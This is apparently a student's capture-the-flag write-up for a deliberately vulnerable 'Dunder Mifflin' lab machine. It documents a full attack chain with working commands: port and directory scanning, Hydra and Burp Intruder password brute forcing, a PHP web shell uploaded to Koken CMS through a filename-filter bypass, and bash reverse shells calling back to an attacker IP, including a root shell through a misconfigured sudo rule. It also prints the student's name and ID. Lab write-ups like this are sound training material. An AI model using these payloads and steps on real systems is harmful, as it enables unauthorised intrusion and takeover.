**Name:** AINSYA BATRISYA BINTI ABDULLAH
**ID:** 52215125921
**Flags:** 8 total


## 📁 Repo Structure

```
lab8-writeup/
├── README.md
└── images/        (122 screenshots, numbered to match each step below)
```

---

## Step 1 — Target Discovery

```bash
sudo netdiscover -r <ip/24>
```

![Netdiscover results](images/01-netdiscover.png)

Target identified: `192.168.29.86`

---

## Step 2 — Port Scanning

```bash
nmap -p- -sC -sV -T4 192.168.29.86
```

![Nmap scan results](images/02-nmap-scan.png)

Open ports/services:
- **21** — FTP (vsftpd 3.0.3)
- **22** — SSH (filtered)
- **80** — HTTP (Apache 2.4.29)
- **18888** — HTTP — Koken CMS (Dunder Mifflin)
- **65533** — HTTP (403 Forbidden)

---

## Step 3 — Web Enumeration & Flag 1

```
http://192.168.29.86
```

![Navigating to the target](images/03a-browser-navigate.png)
![Dunder Mifflin "Under Construction" page](images/03-webpage-port80.png)

**View Page Source**, looking for anything hidden in the HTML:

![Page source](images/04-page-source-encoded.png)

A long Base64-looking string turns up in an HTML comment:

![Encoded comment](images/04b-encoded-comment-line.png)

Decode it with **CyberChef**:

![Searching for CyberChef](images/05a-cyberchef-search.png)
![Pasting the encoded string into CyberChef](images/05b-cyberchef-paste.png)
![Adding the "From Base64" operation](images/05-cyberchef-base64.png)

The Base64 decode produces **Morse code**:

![Base64-decoded output (Morse)](images/06-cyberchef-morse-output.png)

Feed that into **From Morse Code**:

![From Morse Code operation](images/06-cyberchef-morse.png)

Decoded plaintext reveals **Flag 1**:

![Flag 1 decoded](images/07-flag1-decoded.png)

---

## Step 4 — Directory Enumeration

### Port 65533

```
http://192.168.29.86:65533
```

![Forbidden on port 65533](images/08-port65533-noaccess.png)

```bash
gobuster dir -u http://192.168.29.86:65533 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

![Gobuster finds /secret](images/09-gobuster-65533.png)

```
http://192.168.29.86:65533/secret
```

![Navigating to /secret](images/09b-browser-secret-url.png)

**Flag 2** found:

![Flag 2 — Schrute Buck](images/10-flag2.png)

### Port 80

```bash
gobuster dir -u http://192.168.29.86:80 -w /usr/share/wordlists/dirb/common.txt --exclude-length 0
```

![Gobuster common wordlist](images/11-gobuster-port80-common.png)

```bash
curl http://192.168.29.86/robots.txt
```

![robots.txt](images/12-robots-txt.png)

Deeper scan reveals two more directories, `nick` and `staffblog`:

```bash
gobuster dir -u http://192.168.29.86:80 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

![Gobuster deep scan — /nick and /staffblog](images/13-gobuster-port80-deep.png)

#### `/staffblog`

![Navigating to /staffblog](images/14a-staffblog-navigate.png)
![Index of /staffblog — CreedThoughts.doc](images/14-staffblog-page.png)

Download and inspect the document:

```bash
cd ~/Downloads
ls
```

![Downloads listing with CreedThoughts.doc](images/15-creedthoughts-doc.png)

```bash
file CreedThoughts.doc
```

![File type check](images/15b-creedthoughts-filetype.png)

```bash
sudo apt install catdoc   # if not already installed
catdoc CreedThoughts.doc
```

![catdoc output — Creed's blog post](images/16-catdoc-output.png)

Scrolling further down the document reveals **Flag 3** and an important reminder:

![Flag 3 + password reminder](images/16b-catdoc-flag3.png)

> *"The IT guy told that my password is not safe enough... I added 3 digits to the end so it's supersafe now."*

#### `/nick`

![Index of /nick — nick.pcap](images/17-nick-directory.png)

```bash
cd ~/Downloads
ls
```

![Downloads listing with nick.pcap](images/17b-downloads-nick-pcap.png)

```bash
file nick.pcap
```

![pcap file type](images/18-nick-pcap-filetype.png)

```bash
wireshark nick.pcap
```

![Wireshark — FTP session overview](images/19-wireshark-overview.png)

Following the FTP stream reveals a plaintext login:

![Wireshark — USER creed / PASS creed](images/19b-wireshark-creds.png)

```
user: creed
pass: creed
```

But per the reminder from Flag 3, 3 digits are appended to the real password. Generate and prepend candidates:

```bash
crunch 3 3 0123456789 > numbers.txt
```

![crunch generating 3-digit combos](images/20-crunch-numbers.png)

```bash
sed 's/^/creed/' numbers.txt > passwords.txt
```

![sed building the password list](images/20b-sed-passwords.png)

---

## FTP Brute Force & Flag 4

```bash
hydra -l creed -P passwords.txt ftp://192.168.29.86
```

![Hydra finds creed:creed223](images/21-hydra-bruteforce.png)

```bash
ftp 192.168.29.86
# username: creed
# password: creed223
```

![FTP login successful](images/22-ftp-login.png)

```bash
ls
```

![FTP directory listing — archive.zip, reminder.txt](images/22b-ftp-ls.png)

```bash
get archive.zip
get reminder.txt
```

![Downloading both files](images/23-ftp-files.png)

```bash
bye
```

![Exiting FTP session](images/23b-ftp-bye.png)

```bash
cat reminder.txt
```

![reminder.txt — Flag 4](images/24-reminder-flag4.png)

The reminder hints that the zip password is a quote that made Michael laugh but offended Pam. Searching that quote:

![Searching the quote](images/24b-google-search-quote.png)
![Article revealing the zip password ("big boobz")](images/25-zip-password-article.png)

---

## Archive Extraction & Koken CMS Access

```bash
unzip archive.zip
```

![Unzipping archive.zip with the found password](images/25b-unzip-archive.png)

```bash
cat email
```

![Contents of the email file — use Angela's profile](images/26-email-contents.png)

The email hints: log in as Angela, and her password is probably one of her cat's names.

```
http://192.168.29.86:18888
```

![Navigating to port 18888](images/27-port18888-navigate.png)
![Dunder Mifflin / Angela's profile page](images/27b-angela-profile-essays.png)

Searching for Angela's cat names (a running joke from *The Office*):

![Googling Angela's cats](images/28-google-angela-cats.png)

```bash
nano cat.txt
```

![Typing the cat names into a wordlist](images/28b-nano-cat-txt.png)

```bash
cat cat.txt
```

![Final cat.txt wordlist](images/29-cat-names-list.png)

### Brute-forcing the Koken Login with Burp Suite

```bash
burpsuite
```

![Launching Burp Suite](images/30-burpsuite-launch.png)
![Intercept tab — Intercept On](images/30b-burp-intercept-on.png)

Configure Firefox to proxy through Burp:

![Firefox menu → Settings](images/31-firefox-settings-menu.png)
![Firefox Network Settings](images/31b-firefox-network-settings.png)
![Manual proxy: 127.0.0.1:8080](images/32-firefox-proxy-settings.png)

```
http://192.168.29.86:18888/admin
```

![Navigating to the Koken admin login](images/33-koken-admin-navigate.png)
![Koken login page](images/34-koken-login-page.png)

Submit Angela's email with any password to capture the request:

![Submitting a test login](images/34b-koken-login-attempt.png)

In Burp, right-click the captured request → **Send to Intruder**:

![Send to Intruder](images/35-burp-send-to-intruder.png)
![Intruder — request/target view](images/36-burp-intruder-payloads.png)

Mark only the password value as the payload position:

![Marking the password payload position](images/36b-burp-intruder-positions.png)

Load `cat.txt` as the payload list:

![Payloads tab — loading cat.txt](images/37-burp-payloads-list.png)
![Intruder fully configured](images/37b-burp-intruder-full-window.png)

Start the attack — one request returns a different status/length, revealing the correct password:

![Attack results — Crincklepuss stands out](images/38-burp-attack-result.png)

**Password found: `Crincklepuss`**

Log in to Koken CMS:

![Logging in with the cracked password](images/39-koken-login-filled.png)
![Koken CMS dashboard](images/40-koken-logged-in-dashboard.png)

---

## Step 5 — Reverse Shell via Koken CMS

Revisit the public site to check the CMS version:

![Revisiting port 18888](images/42-port18888-revisit.png)
![Dunder Mifflin public page](images/42b-dundermifflin-page.png)

**View Page Source** reveals the Koken version:

![Page source — Koken 0.22.24](images/43-page-source-koken-version.png)

This version is vulnerable to an authenticated arbitrary file upload. Search Exploit-DB:

```bash
searchsploit koken
```

![Searchsploit results](images/44-searchsploit-koken.png)

```bash
searchsploit -m 48706
```

![Copying the exploit PoC locally](images/44b-searchsploit-copy.png)

```bash
nano 48706.txt
```

![Exploit steps from the PoC](images/45-exploit-48706-steps.png)

### Build the Web Shell

```bash
nano image.php
```

```php
<?php system($_GET['cmd']); ?>
```

![Creating image.php](images/49-nano-image-php.png)
![PHP payload content](images/49b-image-php-content.png)

Rename it to bypass Koken's image-only upload filter:

```bash
mv image.php image.php.jpg
```

![Renaming to image.php.jpg](images/50-rename-image-php-jpg.png)
![Full Downloads listing](images/50b-downloads-full-listing.png)

### Prepare the Reverse Shell Payload

Reference a reverse shell one-liner:

![Searching for a reverse shell cheat sheet](images/51-reverse-shell-cheatsheet-search.png)
![Bash reverse shell one-liner](images/51b-bash-reverseshell-oneliner.png)

Start a listener:

```bash
sudo nc -nlvp 5555
```

![Netcat listener on port 5555](images/52-netcat-listener.png)

Edit the web shell to call back to the attacker IP:

```php
<?php
shell_exec("bash -c 'bash -i >& /dev/tcp/192.168.29.205/5555 0>&1'");
?>
```

![Final reverse shell payload](images/53-webshell-payload.png)

### Set Up Burp Intercept (again) for the Upload

![Searching for Burp Suite in the taskbar](images/46a-search-burpsuite-taskbar.png)
![Launching Burp Suite](images/46-burpsuite-launch-2.png)
![Firefox menu](images/47-firefox-menu.png)
![Firefox network settings](images/47b-firefox-network-settings.png)
![Manual proxy configuration](images/48-firefox-proxy-settings.png)

### Upload via Koken CMS

![Koken "Import content" dialog](images/54-koken-import-modal.png)
![Selecting image.php.jpg in the file picker](images/54b-file-upload-dialog.png)

### Bypass the Filter in Burp

With intercept on, catch the upload POST request:

![Intercepted POST /api.php?/content request](images/55-burp-intercept-upload-request.png)
![Request headers (Pretty view)](images/55b-burp-request-headers.png)
![Multipart chunk / content-disposition](images/56-burp-request-chunk.png)

Find the filename field and change it:

![Original filename: image.php.jpg](images/57-burp-filename-original.png)
![Changed filename: image.php](images/57b-burp-filename-changed.png)

Forward the request(s) until none remain:

![Forwarding requests in Burp](images/58-burp-forward-requests.png)

### Shell Connected

```bash
sudo nc -nlvp 5555
```

![Reverse shell connects as www-data](images/59-shell-connected.png)

Upgrade to a full TTY:

```bash
which python3
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm-256color
```

![Upgrading to a full PTY shell](images/59b-pty-upgrade.png)

---

## Local Enumeration

```bash
cd /home
ls -alh
```

![/home — creed, dwight, michael users](images/60-home-enum-creed.png)
![Enumerating /home/dwight](images/60b-home-enum-dwight.png)
![Enumerating /home/michael — finds .sus.txt and script](images/60c-home-enum-michael.png)

```bash
cd /home/michael/.ssh
```

![Permission denied on .ssh](images/61-ssh-permission-denied.png)

```bash
cd /opt
cd /var
ls -alh
```

![Enumerating /opt and /var](images/62-local-enum-opt-var.png)
![/var listing continued → cd backups](images/62b-var-ls-backups.png)

```bash
cd /var/backups
ls -alh
```

![/var/backups — shadow.bak, passwd.bak, group.bak](images/63-var-backups-listing.png)

```bash
cd /var
ls -alh
cd www
```

![Back to /var, heading into /var/www](images/63b-var-cd-www.png)

```bash
ls -alh
```

![/var/www — html, html2, koken](images/64-var-www-listing.png)

```bash
cd html
ls -alh
```

![/var/www/html — _hint_, nick, robots.txt, staffblog](images/65-var-www-html-listing.png)

---

## The `_hint_` Directory & Flag 6

```bash
cd _hint_
ls -alh
```

![_hint_ directory — knockknock1/2/3.jpg](images/66-hint-directory-listing.png)

```bash
cat index.html
```

![index.html contents](images/66b-hint-index-html.png)

Download all three images to the attacker machine:

```bash
wget http://192.168.29.86/_hint_/knockknock1.jpg
wget http://192.168.29.86/_hint_/knockknock2.jpg
wget http://192.168.29.86/_hint_/knockknock3.jpg
```

![wget knockknock1.jpg](images/67-wget-knockknock1.png)
![wget knockknock2.jpg](images/67b-wget-knockknock2.png)
![wget knockknock3.jpg](images/67c-wget-knockknock3.png)

Inspect EXIF metadata (e.g. with `exiftool`):

![Flag 6 found in metadata, plus a comment about port knocking](images/68-exiftool-flag6.png)

**Flag 6** obtained, along with a comment revealing a port-knock sequence.

---

## Port Knocking & SSH — Flag 7

```bash
knock 192.168.29.86 5000 7000 9000
sudo nmap -sS -p 22 192.168.29.86
```

![Knocking the sequence — port 22 opens](images/69-knock-sequence.png)

An SSH private key (`michael`) was found earlier during FTP/local enumeration. Set permissions and connect:

```bash
chmod 600 michael
ssh -i michael michael@192.168.29.86
```

![SSH key passphrase prompt](images/70-ssh-key-passphrase.png)

The key is passphrase-protected — crack it with `ssh2john` + `john`:

```bash
ssh2john michael > hashes
john --wordlist=/usr/share/wordlists/rockyou.txt hashes
```

![John cracks the SSH key passphrase: mypassword1234](images/70b-john-crack-sshkey.png)

Log in and check for hidden files:

```bash
cat .sus.txt
```

![Flag 7](images/71-flag7.png)

---

## Flag 5 — MySQL Database

```bash
cd /var/www/html2
```

![Navigating to /var/www/html2](images/72-cd-html2.png)

```bash
mysql -u <user> -p
show tables;
```

![Koken database tables](images/73-mysql-show-tables.png)

```sql
select * from flag;
```

![Flag 5 from the database](images/74-mysql-flag5.png)

---

## Step 6 — Privilege Escalation (Flag 8 / Root)

```bash
sudo -l
```

![sudo -l — michael can run /home/creed/defuse* as root, NOPASSWD](images/75-sudo-l-output.png)

Misconfigured sudo rule: `michael` can run anything in `/home/creed/` that starts with `defuse` as root, no password required.

### Exploit

Create a malicious reverse shell script and upload it via FTP (as `creed`):

```bash
nano defuse.sh
```

```bash
#!/bin/bash
bash -i >& /dev/tcp/192.168.29.205/<port> 0>&1
```

Upload it, then set executable permission via FTP's `chmod` command. If FTP denies `chmod`, enable it in the server config:

```bash
sudo nano /etc/vsftpd.conf
# chmod_enable=NO
```

![vsftpd.conf before — chmod_enable=NO](images/76-vsftpd-conf-before.png)

```bash
# chmod_enable=YES
sudo service vsftpd restart
```

![vsftpd.conf after — chmod_enable=YES](images/76b-vsftpd-conf-after.png)

Confirm `defuse.sh` is now executable:

```bash
ls -l
```

![defuse.sh with execute permissions in /home/creed](images/77-defuse-sh-permissions.png)

### Execute as Root

Start a listener:

```bash
sudo nc -nlvp 54321
```

Run from the `michael` session:

```bash
sudo /home/creed/defuse.sh
```

![Listener catches the root shell](images/78-root-listener-connected.png)

Confirm root access:

```bash
id
```

![id — uid=0(root)](images/79-id-root.png)

```bash
cat /root/flag.txt
```

![Flag 8 — root access achieved](images/80-flag8-root.png)

**Flag 8** achieved — full root access to the target machine. 🎉

---

## 🏁 Summary of Flags

| Flag # | Method |
|--------|--------|
| 1 | Base64 + Morse decode (CyberChef) from an HTML comment |
| 2 | Gobuster on hidden port 65533 → `/secret` |
| 3 | `CreedThoughts.doc` via catdoc (`/staffblog`) |
| 4 | FTP `reminder.txt`, after cracking the FTP password via Hydra |
| 5 | MySQL `kokendb` → `flag` table |
| 6 | EXIF metadata on `knockknock*.jpg` images in `_hint_` |
| 7 | SSH access via port knocking + cracked SSH key passphrase |
| 8 | Privilege escalation via misconfigured sudoers (`defuse*` script) |

---

## 🛠️ Tools Used

- Netdiscover, Nmap, Gobuster
- CyberChef
- Wireshark
- Crunch, Hydra
- Burp Suite (Proxy + Intruder)
- Searchsploit / Exploit-DB
- Netcat
- Knock (port knocking client)
- ssh2john + John the Ripper
- MySQL client
- catdoc, exiftool, wget

---

*Write-up by **Your Name Here** — for educational/CTF practice purposes only.*
